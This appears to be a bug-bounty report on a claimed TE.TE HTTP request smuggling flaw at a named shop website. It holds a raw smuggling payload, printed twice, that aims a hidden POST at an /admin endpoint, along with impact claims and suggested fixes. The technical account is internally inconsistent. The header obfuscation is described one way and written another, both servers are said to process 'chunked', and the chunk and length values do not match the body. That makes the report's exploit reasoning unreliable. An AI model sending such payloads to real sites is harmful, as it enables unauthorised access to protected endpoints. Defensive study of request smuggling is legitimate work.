## Summary
A **TE.TE HTTP Request Smuggling** vulnerability was identified at `https://www.lenshub.shop/`. By obfuscating the `Transfer-Encoding` header (e.g., `Transfer-Encoding : chunked` with a trailing space), the front-end and back-end servers disagree on which header to process. This desynchronization allows an attacker to inject a smuggled request prefix, potentially poisoning caches, hijacking user sessions, or bypassing security controls.

## Steps to Reproduce
1. Send the following crafted HTTP/1.1 request to the target server:
   ```
   POST / HTTP/1.1
   Host: www.lenshub.shop
   Content-Length: 4
   Transfer-Encoding : chunked
   Transfer-Encoding: chunked

   5e
   POST /admin HTTP/1.1
   Host: internal.admin
   Content-Length: 15

   x=1
   0

   ```
2. Observe that the front-end server processes the obfuscated `Transfer-Encoding : chunked` header (due to lenient parsing), while the back-end uses the second `Transfer-Encoding: chunked` header. This causes the back-end to interpret the smuggled `POST /admin` as a new request.
3. Verify desynchronization by sending a follow-up request and noting that it is appended to the smuggled prefix (e.g., response time deviation or cache poisoning).

## Impact
- **Cache poisoning**: Smuggled requests can poison reverse proxy caches, serving malicious content to legitimate users.
- **Session hijacking**: Attacker can steal session cookies or CSRF tokens by injecting requests that capture user data.
- **Bypass of security controls**: WAF rules, authentication, or rate limiting can be evaded by smuggling requests directly to the back-end.
- **Privilege escalation**: Internal endpoints (e.g., `/admin`) may be exposed without proper authorization.

## Proof of Concept (payload in code block)
```http
POST / HTTP/1.1
Host: www.lenshub.shop
Content-Length: 4
Transfer-Encoding : chunked
Transfer-Encoding: chunked

5e
POST /admin HTTP/1.1
Host: internal.admin
Content-Length: 15

x=1
0

```

## Suggested Fix
1. **Strict header validation**: Reject any request containing multiple `Transfer-Encoding` headers or malformed variants (e.g., extra spaces, tabs, or obfuscation).
2. **Normalize headers**: Use a strict parser that discards or rejects non-standard header formatting.
3. **Upgrade to HTTP/2**: HTTP/2 eliminates ambiguity by using a binary framing protocol, preventing smuggling via header manipulation.
4. **Disable HTTP/1.1 keep-alive**: If HTTP/2 is not feasible, disable connection reuse to limit the impact of desynchronization.

## Severity Justification
**High** – This vulnerability enables request smuggling, which can lead to cache poisoning, session hijacking, and bypass of security controls. The attack is remotely exploitable without authentication, and the impact on data confidentiality and integrity is significant. While CVSS is not provided, the risk aligns with a high-severity classification per OWASP and HackerOne guidelines.